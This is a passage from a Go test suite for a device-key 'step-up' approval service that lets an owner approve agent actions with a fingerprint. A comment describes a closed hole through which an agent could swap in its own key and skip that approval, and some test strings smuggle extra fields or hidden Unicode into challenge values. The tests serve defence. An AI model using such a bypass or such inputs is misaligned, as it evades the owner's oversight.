// Copyright 2026 Marcelo Cantos
// SPDX-License-Identifier: Apache-2.0

package service

import (
	"bytes"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"log"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// stepUpFinger stands for a device's step-up key: a real P-256 key, which
// signs as the device's secure hardware does after a fingerprint.
type stepUpFinger struct {
	key    *ecdsa.PrivateKey
	public string
}

func newStepUpFinger(t testing.TB) *stepUpFinger {
	t.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	der, err := x509.MarshalPKIXPublicKey(&key.PublicKey)
	if err != nil {
		t.Fatal(err)
	}
	return &stepUpFinger{key: key, public: base64.StdEncoding.EncodeToString(der)}
}

func (f *stepUpFinger) sign(text string) string {
	sum := sha256.Sum256([]byte(text))
	sig, err := ecdsa.SignASN1(rand.Reader, f.key, sum[:])
	if err != nil {
		panic(err)
	}
	return base64.StdEncoding.EncodeToString(sig)
}

// stepUpFixture is a book with two listed devices, fold and pippa, and a
// clock a test moves. fold is enrolled.
type stepUpFixture struct {
	book   *stepUpBook
	now    time.Time
	listed map[string]bool
	fold   *stepUpFinger
	path   string
	// names are devices' names where not the id with a capital.
	names map[string]string
}

func newStepUpFixture(t *testing.T) *stepUpFixture {
	t.Helper()
	f := &stepUpFixture{now: time.UnixMilli(1_800_000_000_000), listed: map[string]bool{"fold": true, "pippa": true}, fold: newStepUpFinger(t)}
	f.path = filepath.Join(t.TempDir(), "step-up.json")
	f.open(t)
	f.enrol("fold", f.fold)
	return f
}

// open opens the book from its file, as a new process does.
func (f *stepUpFixture) open(t *testing.T) {
	t.Helper()
	book, err := openStepUpBook(f.path, func(d string) bool { return f.listed[d] }, func(d string) string {
		if name, ok := f.names[d]; ok {
			return name
		}
		return strings.ToUpper(d[:1]) + d[1:]
	})
	if err != nil {
		t.Fatal(err)
	}
	book.now = func() time.Time { return f.now }
	book.policy = testAttestPolicy()
	// What an iPhone's or iPad's key goes through once it may approve.
	// TestAnAppleDeviceIsNotAnApproverYet holds the service's own setting.
	book.appleApproves = true
	f.book = book
}

// enrol presents the finger's key as the device's host does, with its
// hardware's attestation for the challenge the service asks of that device.
func (f *stepUpFixture) enrol(device string, finger *stepUpFinger) {
	f.book.offer(device, finger.offer(attestKey{challenge: f.book.view(device).ask}))
}

// enrolApproved is enrol for a device's first key while fold approves: the
// key is attested, and still waits for fold's fingerprint, given here.
func (f *stepUpFixture) enrolApproved(t *testing.T, device string, finger *stepUpFinger) {
	t.Helper()
	f.enrol(device, finger)
	c := f.pendingEnrol(t, device)
	if problem := f.book.answer("fold", c.ID, "approve", "", f.fold.sign(c.Text)); problem != "" {
		t.Fatal(problem)
	}
}

// dismissal is a pad's own challenge for the Dismiss of a warning, as its
// card makes it from the service's words for it.
func (f *stepUpFixture) dismissal(w stepUpWarning) StepUpChallenge {
	return StepUpChallenge{Action: stepUpDismiss, Subject: w.subject(), Summary: w.prompt(), Detail: stepUpDetailDigest(nil), Nonce: "w" + w.ID,
		Expires: f.now.Add(90 * time.Second).UnixMilli()}
}

// dismiss is the owner's Dismiss of a warning on a device, with its finger.
// It answers why the dismissal was not taken.
func (f *stepUpFixture) dismiss(device string, finger *stepUpFinger, w stepUpWarning) string {
	text := f.dismissal(w).Text()
	return f.book.answer(device, "key-"+w.ID, "seen", text, finger.sign(text))
}

func (f *stepUpFixture) ask(t *testing.T, subject string) stepUpRecord {
	t.Helper()
	r, err := f.book.request("publish", subject, "Publish app at abc1234: 1 sensitive-term match", []StepUpLine{{Label: "README.md:3", Text: "a term"}}, 0)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func (f *stepUpFixture) status(t *testing.T, id string) string {
	t.Helper()
	r, ok := f.book.status(id)
	if !ok {
		return "unknown"
	}
	return r.Status
}

func TestAStepUpChallengeHasOneForm(t *testing.T) {
	c := StepUpChallenge{Action: "publish", Subject: "repo=app;head=abc", Summary: "Publish app — 2 matches", Detail: stepUpDetailDigest(nil), Nonce: "N0nce_-1234567890", Expires: 1_800_000_600_000}
	text := c.Text()
	want := "jevons-step-up/1\naction=publish\nsubject=repo=app;head=abc\nsummary=Publish app — 2 matches\ndetail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945\nnonce=N0nce_-1234567890\nexpires=1800000600000\n"
	if text != want {
		t.Fatalf("%q", text)
	}
	if got, err := ParseStepUp(text); err != nil || got != c {
		t.Fatalf("%+v %v", got, err)
	}
	for name, bad := range map[string]string{
		"no magic":           strings.Replace(text, stepUpMagic, "jevons-step-up/2", 1),
		"not a step-up":      "GET / HTTP/1.1\n",
		"no final newline":   strings.TrimSuffix(text, "\n"),
		"extra line":         text + "more=1\n",
		"fields reordered":   "jevons-step-up/1\nsubject=s\naction=publish\nsummary=x\ndetail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945\nnonce=abc\nexpires=5\n",
		"carriage returns":   strings.ReplaceAll(text, "\n", "\r\n"),
		"action not a slug":  strings.Replace(text, "action=publish", "action=Publish Now", 1),
		"empty subject":      strings.Replace(text, "subject=repo=app;head=abc", "subject=", 1),
		"bidi override":      strings.Replace(text, "Publish app", "Publish \u202eppa", 1),
		"zero width":         strings.Replace(text, "Publish app", "Publish\u200b app", 1),
		"a tab":              strings.Replace(text, "Publish app", "Publish\tapp", 1),
		"padded value":       strings.Replace(text, "summary=Publish", "summary= Publish", 1),
		"expires 0":          strings.Replace(text, "expires=1800000600000", "expires=0", 1),
		"expires +":          strings.Replace(text, "expires=1800000600000", "expires=+1800000600000", 1),
		"expires leading 0":  strings.Replace(text, "expires=1800000600000", "expires=01800000600000", 1),
		"expires hex":        strings.Replace(text, "expires=1800000600000", "expires=0x10", 1),
		"nonce with space":   strings.Replace(text, "nonce=N0nce_-1234567890", "nonce=a b", 1),
		"too long":           strings.Replace(text, "subject=repo=app;head=abc", "subject="+strings.Repeat("a", 513), 1),
		"invalid utf-8":      strings.Replace(text, "Publish app", "Publish \xff", 1),
		"empty":              "",
		"no detail line":     strings.Replace(text, "detail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945\n", "", 1),
		"detail not hex":     strings.Replace(text, "detail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945", "detail="+strings.Repeat("g", 64), 1),
		"detail uppercase":   strings.Replace(text, "detail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945", "detail="+strings.Repeat("A", 64), 1),
		"detail short":       strings.Replace(text, "detail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945", "detail=abc", 1),
		"detail after nonce": "jevons-step-up/1\naction=publish\nsubject=s\nsummary=x\nnonce=abc\ndetail=4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945\nexpires=5\n",
	} {
		if _, err := ParseStepUp(bad); err == nil {
			t.Errorf("%s: parsed", name)
		}
	}
}

// The vectors the hosts' parsers are tested against are what this parser
// says: testdata/step-up-vectors.json is kept by hand and checked here.
func TestStepUpVectorsAreWhatTheParserSays(t *testing.T) {
	type vector struct {
		Name      string `json:"name"`
		Challenge string `json:"challenge"`
		Valid     bool   `json:"valid"`
		Action    string `json:"action,omitempty"`
		Summary   string `json:"summary,omitempty"`
		Detail    string `json:"detail,omitempty"`
	}
	path := filepath.Join("testdata", "step-up-vectors.json")
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	var vectors []vector
	if err := json.Unmarshal(data, &vectors); err != nil {
		t.Fatal(err)
	}
	valid := 0
	for _, v := range vectors {
		c, err := ParseStepUp(v.Challenge)
		if (err == nil) != v.Valid {
			t.Errorf("%s: valid %v, the parser says %v", v.Name, v.Valid, err)
			continue
		}
		if v.Valid {
			valid++
			if c.Action != v.Action || c.Summary != v.Summary || c.Detail != v.Detail {
				t.Errorf("%s: action %q summary %q", v.Name, c.Action, c.Summary)
			}
		}
	}
	if valid < 3 || len(vectors)-valid < 12 {
		t.Fatalf("%d valid and %d invalid vectors: too few to hold a host's parser to", valid, len(vectors)-valid)
	}
}

func TestOnlyAnEnrolledKeysSignatureApproves(t *testing.T) {
	f := newStepUpFixture(t)
	r := f.ask(t, "repo=app;head=abc;hits=1;for=push")
	if r.Status != "pending" || r.Expires != f.now.Add(stepUpTTL).UnixMilli() {
		t.Fatalf("%+v", r)
	}
	other := newStepUpFinger(t)
	for name, try := range map[string]struct{ device, signature string }{
		"no signature":           {"fold", ""},
		"not a signature":        {"fold", "YXBwcm92ZWQ="},
		"another key":            {"fold", other.sign(r.Text)},
		"over another challenge": {"fold", f.fold.sign(strings.Replace(r.Text, "head=abc", "head=abd", 1))},
		"a device not enrolled":  {"pippa", f.fold.sign(r.Text)},
		"a device not known":     {"agent", f.fold.sign(r.Text)},
	} {
		if problem := f.book.answer(try.device, r.ID, "approve", "", try.signature); problem == "" {
			t.Errorf("%s: no problem said", name)
		}
		if got := f.status(t, r.ID); got != "pending" {
			t.Fatalf("%s: %s", name, got)
		}
		if ok, _ := f.book.redeem(r.ID); ok {
			t.Fatalf("%s: redeemed", name)
		}
	}
	// Every rejection is told to the device that tried, not swallowed.
	if v := f.book.view("fold"); len(v.results) != 1 || !strings.Contains(v.results[r.ID], "did not verify") {
		t.Fatalf("%+v", v.results)
	}
	// A decision that is neither word is nothing.
	f.book.answer("fold", r.ID, "approved", "", f.fold.sign(r.Text))
	f.book.answer("fold", r.ID, "", "", f.fold.sign(r.Text))
	if got := f.status(t, r.ID); got != "pending" {
		t.Fatal(got)
	}
	if problem := f.book.answer("fold", r.ID, "approve", "", f.fold.sign(r.Text)); problem != "" {
		t.Fatal(problem)
	}
	if got := f.status(t, r.ID); got != "approved" {
		t.Fatal(got)
	}
	// Spent once, and only once, and the spending outlives the process.
	if ok, status := f.book.redeem(r.ID); !ok || status != "approved" {
		t.Fatal(status)
	}
	if ok, status := f.book.redeem(r.ID); ok || status != "spent" {
		t.Fatal(status)
	}
	f.open(t)
	if ok, status := f.book.redeem(r.ID); ok || status != "spent" {
		t.Fatalf("after a restart: %s", status)
	}
	// The same thing asked again is a new challenge, not the spent approval.
	again := f.ask(t, "repo=app;head=abc;hits=1;for=push")
	if again.ID == r.ID || again.Status != "pending" {
		t.Fatalf("%+v", again)
	}
}

func TestAnApprovalIsOfOneChallengeForAShortTime(t *testing.T) {
	f := newStepUpFixture(t)
	r := f.ask(t, "repo=app;head=abc")
	// Asked again while it waits, the new one takes its place: one card.
	again := f.ask(t, "repo=app;head=abc")
	if again.ID == r.ID || f.status(t, r.ID) != "cancelled" {
		t.Fatal("two cards for the same request")
	}
	r = again
	// Another subject is another challenge, and one's signature is not the other's.
	other := f.ask(t, "repo=app;head=abd")
	if problem := f.book.answer("fold", other.ID, "approve", "", f.fold.sign(r.Text)); problem == "" {
		t.Fatal("a signature over one challenge approved another")
	}
	// A lapsed challenge is not approved by a signature that arrives late.
	signature := f.fold.sign(r.Text)
	f.now = f.now.Add(stepUpTTL)
	if problem := f.book.answer("fold", r.ID, "approve", "", signature); !strings.Contains(problem, "lapsed") {
		t.Fatalf("%q", problem)
	}
	if got := f.status(t, r.ID); got != "expired" {
		t.Fatal(got)
	}
	if ok, _ := f.book.redeem(r.ID); ok {
		t.Fatal("redeemed a lapsed challenge")
	}
	// An approval not redeemed before the challenge lapses is lost too.
	r = f.ask(t, "repo=app;head=abe")
	f.book.answer("fold", r.ID, "approve", "", f.fold.sign(r.Text))
	f.now = f.now.Add(stepUpTTL)
	if ok, _ := f.book.redeem(r.ID); ok {
		t.Fatal("redeemed after the expiry")
	}
	// Settled rows go, ten minutes on.
	f.now = f.now.Add(stepUpKeep)
	f.book.sweep()
	if v := f.book.view("fold"); len(v.records) != 0 {
		t.Fatalf("%+v", v.records)
	}
	// A requester may not ask for longer than the most.
	long, err := f.book.request("publish", "repo=long", "Publish long", nil, time.Hour)
	if err != nil || long.Expires != f.now.Add(stepUpMaxTTL).UnixMilli() {
		t.Fatalf("%+v %v", long, err)
	}
}

func TestARefusalStandsAndAnyPadMayRefuse(t *testing.T) {
	f := newStepUpFixture(t)
	r := f.ask(t, "repo=app;head=abc")
	// pippa has no key: it cannot approve, and it can refuse.
	if problem := f.book.answer("pippa", r.ID, "refuse", "", ""); problem != "" {
		t.Fatal(problem)
	}
	if got := f.status(t, r.ID); got != "refused" {
		t.Fatal(got)
	}
	// A signature after the refusal changes nothing.
	f.book.answer("fold", r.ID, "approve", "", f.fold.sign(r.Text))
	if ok, _ := f.book.redeem(r.ID); ok {
		t.Fatal("redeemed a refused challenge")
	}
	// Asked again at once: refused, with no new card for the owner.
	again := f.ask(t, "repo=app;head=abc")
	if again.Status != "refused" || again.ID != "" {
		t.Fatalf("%+v", again)
	}
	if v := f.book.view("fold"); len(stepUpTopics(v.records, nil)) != 0 {
		t.Fatal("a refused subject raised a topic again")
	}
	f.now = f.now.Add(stepUpStands)
	if again = f.ask(t, "repo=app;head=abc"); again.Status != "pending" {
		t.Fatalf("after the refusal has stood its time: %+v", again)
	}
	// The detail is the requester's words: gone from the record once it settles.
	f.book.answer("fold", again.ID, "refuse", "", "")
	if got, _ := f.book.status(again.ID); got.Detail != nil {
		t.Fatalf("%+v", got.Detail)
	}
}

func TestARequesterCannotApproveOrNag(t *testing.T) {
	f := newStepUpFixture(t)
	// The service's own actions are not a requester's to ask for.
	for _, action := range []string{stepUpRunOnMac, stepUpEnrolKey} {
		if _, err := f.book.request(action, "x", "y", nil, 0); err == nil {
			t.Fatalf("%s was asked for locally", action)
		}
	}
	// What a requester says must stand on a line of a challenge.
	for name, bad := range map[string][3]string{
		"an action with spaces":   {"do it", "s", "x"},
		"a subject of two lines":  {"publish", "a\nb", "x"},
		"a summary that hides":    {"publish", "s", "Publish \u202eppa"},
		"a summary with a return": {"publish", "s", "x\rnonce=1"},
		"an empty summary":        {"publish", "s", ""},
	} {
		if _, err := f.book.request(bad[0], bad[1], bad[2], nil, 0); err == nil {
			t.Errorf("%s: asked", name)
		}
	}
	if _, err := f.book.request("publish", "s", "x", []StepUpLine{{Label: "a\nb", Text: "c"}}, 0); err == nil {
		t.Error("a detail label of two lines")
	}
	// No command approves.
	r := f.ask(t, "repo=app")
	for _, op := range []string{"approve", "answer", "sign", "enrol", "offer", ""} {
		if reply := f.book.command(StepUpCommand{Op: op, ID: r.ID}); reply.Problem == "" {
			t.Errorf("op %q was understood", op)
		}
	}
	if reply := f.book.command(StepUpCommand{Op: "redeem", ID: r.ID, Secret: r.secret}); reply.Redeemed || reply.Status != "pending" {
		t.Fatalf("%+v", reply)
	}
	// The rate: eight waiting at once.
	for i := range stepUpWaiting - 1 {
		f.ask(t, "repo=app;n="+strings.Repeat("i", i+1))
	}
	if _, err := f.book.request("publish", "repo=one-too-many", "x", nil, 0); err == nil || !strings.Contains(err.Error(), "too many") {
		t.Fatalf("%v", err)
	}
	// With no device that can approve, nothing is asked.
	f.listed["fold"] = false
	f.now = f.now.Add(time.Hour)
	if reply := f.book.command(StepUpCommand{Op: "request", Action: "publish", Subject: "s", Summary: "x"}); reply.Status != "unavailable" {
		t.Fatalf("%+v", reply)
	}
}

// pendingEnrol is the enrol-key challenge that waits, as a device sees it.
func (f *stepUpFixture) pendingEnrol(t *testing.T, device string) stepUpRecord {
	t.Helper()
	for _, c := range f.book.view(device).records {
		if c.Status == "pending" && c.Action == stepUpEnrolKey {
			return c
		}
	}
	t.Fatalf("no key waits for approval")
	return stepUpRecord{}
}

func (f *stepUpFixture) warnings(kind string) []stepUpWarning {
	var out []stepUpWarning
	for _, w := range f.book.view("fold").warnings {
		if w.Kind == kind {
			out = append(out, w)
		}
	}
	return out
}

// A device's first key is taken on its hardware's attestation and nothing
// less; any other key waits for another enrolled device's fingerprint.
func TestAFirstKeyIsTakenOnlyOnItsAttestation(t *testing.T) {
	f := newStepUpFixture(t)
	if v := f.book.view("fold"); v.state != "enrolled" || v.ask == "" || len(f.warnings("enrolled")) != 1 {
		t.Fatalf("%+v", v)
	}
	// A device that is not listed enrols nothing, attested or not.
	stranger := newStepUpFinger(t)
	f.book.offer("agent", stranger.offer(attestKey{challenge: f.book.view("agent").ask}))
	if got := f.book.keys(); len(got) != 1 {
		t.Fatalf("%+v", got)
	}
	// Nor does something that is not a P-256 key in its one encoding.
	f.book.offer("pippa", stepUpOffer{PublicKey: "bm90IGEga2V5"})
	f.book.offer("pippa", stepUpOffer{PublicKey: f.fold.public + "\n"})
	if v := f.book.view("pippa"); v.state != "waiting" {
		t.Fatal(v.state)
	}
	// An attestation that does not hold is not taken, is not put to anyone
	// for approval, and the device is told why.
	pippa := newStepUpFinger(t)
	ask := f.book.view("pippa").ask
	for name, k := range map[string]attestKey{
		"made for another challenge": {challenge: "what-someone-else-asked"},
		"made for fold's challenge":  {challenge: f.book.view("fold").ask},
		"a software key":             {challenge: ask, levels: []int{0, 0}},
		"signs with no fingerprint":  {challenge: ask, hardware: map[int]any{attestNoAuthRequired: nil}},
	} {
		f.book.offer("pippa", pippa.offer(k))
		if v := f.book.view("pippa"); v.state != "waiting" || !strings.HasPrefix(v.problem, "This device's fingerprint key was not taken: ") || len(v.records) != 0 {
			t.Fatalf("%s: %+v", name, v)
		}
	}
	// Attested, and still not taken by itself: fold approves, so a new
	// approver is fold's to approve. What fold signs names the key and the
	// digest of the attestation it came with.
	offered := pippa.offer(attestKey{challenge: ask})
	f.book.offer("pippa", offered)
	if v := f.book.view("pippa"); v.state != "approval" || len(f.book.keys()) != 1 || len(f.warnings("enrolled")) != 1 {
		t.Fatalf("an attested first key was taken with no fingerprint while fold approves: %+v", v)
	}
	first := f.pendingEnrol(t, "pippa")
	if want := "device=pippa;key=" + stepUpKeyName(pippa.public) + ";attest=" + stepUpAttestDigest(offered.Attestation); first.Subject != want || first.Enrols != "pippa" {
		t.Fatalf("%q, want %q", first.Subject, want)
	}
	// Its own key does not approve it, and neither does a signature over
	// the same key with another attestation.
	if problem := f.book.answer("pippa", first.ID, "approve", "", pippa.sign(first.Text)); problem == "" || len(f.book.keys()) != 1 {
		t.Fatalf("a device approved its own first key: %q", problem)
	}
	other := strings.Replace(first.Text, ";attest="+stepUpAttestDigest(offered.Attestation), ";attest="+strings.Repeat("0", 64), 1)
	if problem := f.book.answer("fold", first.ID, "approve", "", f.fold.sign(other)); problem == "" || len(f.book.keys()) != 1 {
		t.Fatalf("an approval of another attestation enrolled the key: %q", problem)
	}
	if problem := f.book.answer("fold", first.ID, "approve", "", f.fold.sign(first.Text)); problem != "" {
		t.Fatal(problem)
	}
	if v := f.book.view("pippa"); v.state != "enrolled" || v.problem != "" || v.approvers != "Fold, Pippa" || len(f.warnings("enrolled")) != 2 {
		t.Fatalf("%+v", v)
	}
	if keys := f.book.keys(); keys[1].Device != "pippa" || keys[1].Proof != "tee" {
		t.Fatalf("%+v", keys)
	}
	// Presenting the enrolled key again changes nothing and warns nobody.
	f.enrol("pippa", pippa)
	if len(f.warnings("enrolled")) != 2 {
		t.Fatal("warned again")
	}

	// A different key from fold is not taken, attested or not: its old key
	// still decides, and the new one waits for pippa.
	replaced := newStepUpFinger(t)
	f.enrol("fold", replaced)
	v := f.book.view("fold")
	if v.state != "changed" || v.key != stepUpKeyName(f.fold.public) {
		t.Fatalf("%+v", v)
	}
	enrol := f.pendingEnrol(t, "fold")
	if enrol.Enrols != "fold" {
		t.Fatalf("%+v", enrol)
	}
	// What the owner is asked names the device, its pairing and the key,
	// and all of it is inside what is signed.
	shown := stepUpDetailText(enrol.Detail)
	for _, want := range []string{"Fold", `"fold"`, stepUpKeyName(replaced.public)[:16], "secure hardware attests"} {
		if !strings.Contains(shown, want) {
			t.Fatalf("%s is not shown: %s", want, shown)
		}
	}
	if c, err := ParseStepUp(enrol.Text); err != nil || c.Detail != stepUpDetailDigest(enrol.Detail) || c.Subject != stepUpEnrolSubject("fold", replaced.public, f.book.state.Keys["fold"].OfferedAttest) || !stepUpDigest.MatchString(f.book.state.Keys["fold"].OfferedAttest) {
		t.Fatalf("%+v %v", c, err)
	}
	r := f.ask(t, "repo=app")
	if problem := f.book.answer("fold", r.ID, "approve", "", replaced.sign(r.Text)); problem == "" {
		t.Fatal("the offered key approved before it was enrolled")
	}
	// fold cannot approve its own new key, with either key.
	for _, finger := range []*stepUpFinger{f.fold, replaced} {
		if problem := f.book.answer("fold", enrol.ID, "approve", "", finger.sign(enrol.Text)); !strings.Contains(problem, "another device") {
			t.Fatalf("%q", problem)
		}
	}
	before := len(f.warnings("enrolled"))
	if problem := f.book.answer("pippa", enrol.ID, "approve", "", pippa.sign(enrol.Text)); problem != "" {
		t.Fatal(problem)
	}
	if v := f.book.view("fold"); v.state != "enrolled" || v.key != stepUpKeyName(replaced.public) {
		t.Fatalf("%+v", v)
	}
	// A fingerprint approved that one: it is not a warning.
	if len(f.warnings("enrolled")) != before {
		t.Fatal("an approved key was warned of")
	}
	if problem := f.book.answer("fold", r.ID, "approve", "", f.fold.sign(r.Text)); problem == "" {
		t.Fatal("the replaced key still approves")
	}
	if problem := f.book.answer("fold", r.ID, "approve", "", replaced.sign(r.Text)); problem != "" {
		t.Fatal(problem)
	}
	// Refused by the other device, the offer is dropped, and asked again
	// only once the refusal has stood its time.
	third := newStepUpFinger(t)
	f.enrol("fold", third)
	f.book.answer("pippa", f.pendingEnrol(t, "pippa").ID, "refuse", "", "")
	f.enrol("fold", third)
	for _, c := range f.book.view("pippa").records {
		if c.Status == "pending" && c.Action == stepUpEnrolKey {
			t.Fatal("a refused key was offered again at once")
		}
	}
	if v := f.book.view("fold"); v.key != stepUpKeyName(replaced.public) {
		t.Fatal("a refused key was enrolled")
	}
	// However often the device presents it, and it says so on that device.
	for range 3 {
		f.enrol("fold", third)
		for _, c := range f.book.view("pippa").records {
			if c.Status == "pending" && c.Action == stepUpEnrolKey {
				t.Fatal("a refused key was put up again while the refusal stands")
			}
		}
	}
	if v := f.book.view("fold"); !strings.Contains(v.problem, "was refused on another device") {
		t.Fatalf("the device is not told its key was refused: %q", v.problem)
	}
	// Once the refusal has stood its time it can be asked again.
	f.now = f.now.Add(stepUpStands + time.Minute)
	f.enrol("fold", third)
	if c := f.pendingEnrol(t, "pippa"); c.Enrols != "fold" {
		t.Fatalf("%+v", c)
	}
	if v := f.book.view("fold"); v.problem != "" {
		t.Fatalf("%q", v.problem)
	}
	f.book.answer("pippa", f.pendingEnrol(t, "pippa").ID, "refuse", "", "")
	// Enrolments outlive the process, and a device no longer listed loses its key.
	f.open(t)
	if v := f.book.view("pippa"); v.state != "enrolled" {
		t.Fatal(v.state)
	}
	f.listed["pippa"] = false
	f.book.prune()
	f.listed["pippa"] = true
	if v := f.book.view("pippa"); v.state != "waiting" {
		t.Fatal(v.state)
	}
}

// B2 (2026-12-24): `jevons stepup forget` is open to any process of the
// owner's on the Mac, and a bundle an agent publishes runs on the pad. With
// the first key a device presented taken on trust, the two together put an
// agent's own key in the device's place, with no fingerprint anywhere. Now
// the key after a forget is taken only on the hardware's word, made for a
// challenge that is new since the forget; and both the forget and the
// enrolment stay on every pad until the owner dismisses them.
func TestForgettingAKeyOpensNoWayInWithoutTheHardware(t *testing.T) {
	f := newStepUpFixture(t)
	asked := f.book.view("fold").ask
	old := f.fold.offer(attestKey{challenge: asked})
	if ok, _ := f.book.forget("fold"); !ok {
		t.Fatal("not forgotten")
	}
	if v := f.book.view("fold"); v.state != "waiting" || v.ask == "" || v.ask == asked {
		t.Fatalf("the challenge after a forget: %+v (was %s)", v, asked)
	}
	if got := f.warnings("forgotten"); len(got) != 1 || got[0].Key != stepUpKeyName(f.fold.public) || !strings.Contains(got[0].words(), "Fold") ||
		!strings.Contains(got[0].words(), stepUpKeyName(f.fold.public)[:16]) {
		t.Fatalf("%+v", got)
	}
	agent := newStepUpFinger(t)
	ask := f.book.view("fold").ask
	r, err := f.book.request("publish", "repo=app", "Publish app", nil, 0)
	if err == nil {
		t.Fatalf("asked with no device enrolled: %+v", r)
	}
	for name, o := range map[string]stepUpOffer{
		"a bare key":                         {PublicKey: agent.public},
		"a bare key that says it is android": {PublicKey: agent.public, Platform: "android", Challenge: ask},
		"a key in software":                  agent.offer(attestKey{challenge: ask, levels: []int{0, 0}}),
		"a hardware key with no fingerprint": agent.offer(attestKey{challenge: ask, hardware: map[int]any{attestNoAuthRequired: nil, attestUserAuthType: attestAbsent}}),
		"a key made before the forget":       agent.offer(attestKey{challenge: asked}),
		"the device's own old proof":         old,
	} {
		f.book.offer("fold", o)
		v := f.book.view("fold")
		if v.state != "waiting" || v.problem == "" || len(f.book.keys()) != 0 || len(f.warnings("enrolled")) != 1 {
			t.Fatalf("%s: %+v keys %+v", name, v, f.book.keys())
		}
		// And nothing it signs approves anything: there is nothing to ask.
		if _, err := f.book.request("publish", "repo=app", "Publish app", nil, 0); err == nil {
			t.Fatalf("%s: an approval could be asked for", name)
		}
	}
	// The device itself comes back: a new key, made in its hardware for the
	// new challenge. That is a first key again, and says it followed a forget.
	again := newStepUpFinger(t)
	f.enrol("fold", again)
	if v := f.book.view("fold"); v.state != "enrolled" || v.key != stepUpKeyName(again.public) || v.problem != "" {
		t.Fatalf("%+v", v)
	}
	got := f.warnings("enrolled")
	if len(got) != 2 || !got[1].After || got[1].Key != stepUpKeyName(again.public) || !strings.Contains(got[1].words(), "since its key was forgotten") ||
		!strings.Contains(got[1].words(), stepUpKeyName(again.public)[:16]) || !strings.Contains(got[1].words(), "Fold") {
		t.Fatalf("%+v", got)
	}
	// The warnings are topics of the book's own, which the Mac's local
	// socket cannot name: it has no request that clears one, and its notices
	// live under another prefix.
	topics := stepUpTopics(nil, f.book.view("fold").warnings)
	if len(topics) != 3 {
		t.Fatalf("%+v", topics)
	}
	for id, topic := range topics {
		if !strings.HasPrefix(id, stepUpTopicPrefix+"key-") || strings.HasPrefix(id, "notice:") || topic.Severity != "warning" || topic.Action != "stepup" {
			t.Fatalf("%s %+v", id, topic)
		}
	}
	for _, op := range []string{"dismiss", "clear", "warnings", "unwarn"} {
		if reply := f.book.command(StepUpCommand{Op: op, Device: "fold"}); reply.Problem == "" {
			t.Errorf("op %q was understood", op)
		}
	}
	if len(f.book.view("fold").warnings) != 3 {
		t.Fatal("a warning went")
	}
	// They outlive the process, and time alone does not take them down:
	// only once dismissed do they go, in their own time.
	f.open(t)
	if len(f.book.view("fold").warnings) != 3 {
		t.Fatal("the warnings did not outlive the process")
	}
	f.now = f.now.Add(stepUpWarningKeep)
	f.book.sweep()
	if len(f.book.view("fold").warnings) != 3 {
		t.Fatal("a warning nobody dismissed went with time")
	}
	for _, w := range f.book.view("fold").warnings {
		if why := f.dismiss("fold", again, w); why != "" {
			t.Fatal(why)
		}
	}
	f.now = f.now.Add(stepUpWarningKeep)
	f.book.sweep()
	if len(f.book.view("fold").warnings) != 0 {
		t.Fatal("dismissed warnings were kept for ever")
	}
}

// A key with no proof (an iPhone's or iPad's: the platform gives none) is
// never taken on trust, first or not. It waits for an enrolled device's
// fingerprint, which is told that it has no proof.
func TestAKeyWithNoProofNeedsAnEnrolledDevicesFingerprint(t *testing.T) {
	f := newStepUpFixture(t)
	pippa := newStepUpFinger(t)
	f.book.offer("pippa", pippa.bare())
	v := f.book.view("pippa")
	if v.state != "approval" || v.approvers != "Fold" || len(f.book.keys()) != 1 {
		t.Fatalf("%+v", v)
	}
	enrol := f.pendingEnrol(t, "fold")
	shown := stepUpDetailText(enrol.Detail)
	if enrol.Enrols != "pippa" || !strings.Contains(shown, "cannot prove where its key is kept") || !strings.Contains(shown, "first key") {
		t.Fatalf("%+v", enrol)
	}
	// Its own signature does not approve it, and it approves nothing yet.
	if problem := f.book.answer("pippa", enrol.ID, "approve", "", pippa.sign(enrol.Text)); problem == "" {
		t.Fatal("a key approved itself")
	}
	r := f.ask(t, "repo=app")
	if problem := f.book.answer("pippa", r.ID, "approve", "", pippa.sign(r.Text)); problem == "" {
		t.Fatal("a key that waits approved")
	}
	// Presented again while it waits: still one request.
	f.book.offer("pippa", pippa.bare())
	if n := len(f.book.view("fold").records); n != 2 {
		t.Fatalf("%d challenges", n)
	}
	if problem := f.book.answer("fold", enrol.ID, "approve", "", f.fold.sign(enrol.Text)); problem != "" {
		t.Fatal(problem)
	}
	if v := f.book.view("pippa"); v.state != "enrolled" || v.key != stepUpKeyName(pippa.public) {
		t.Fatalf("%+v", v)
	}
	if keys := f.book.keys(); keys[1].Proof != "approved" {
		t.Fatalf("%+v", keys)
	}
	// A first key is a new approver: the owner is told which, and who approved it.
	warned := f.book.view("fold").warnings
	if w := warned[len(warned)-1]; w.Device != "pippa" || w.Kind != "enrolled" || w.Key != stepUpKeyName(pippa.public) ||
		!strings.Contains(w.words(), "approved with a fingerprint on Fold") || !strings.Contains(w.words(), stepUpKeyName(pippa.public)[:16]) {
		t.Fatalf("%+v: %s", w, w.words())
	}
	if problem := f.book.answer("pippa", r.ID, "approve", "", pippa.sign(r.Text)); problem != "" {
		t.Fatal(problem)
	}
	// Refused, it is not enrolled, and it is not left half-enrolled.
	f.book.forget("pippa")
	f.book.offer("pippa", pippa.bare())
	f.book.answer("fold", f.pendingEnrol(t, "fold").ID, "refuse", "", "")
	f.book.sweep()
	if v := f.book.view("pippa"); v.state != "waiting" || len(f.book.keys()) != 1 {
		t.Fatalf("%+v", v)
	}
	// With no enrolled device at all, a key with no proof has nobody to ask.
	f.book.forget("fold")
	f.now = f.now.Add(stepUpStands)
	f.book.offer("pippa", pippa.bare())
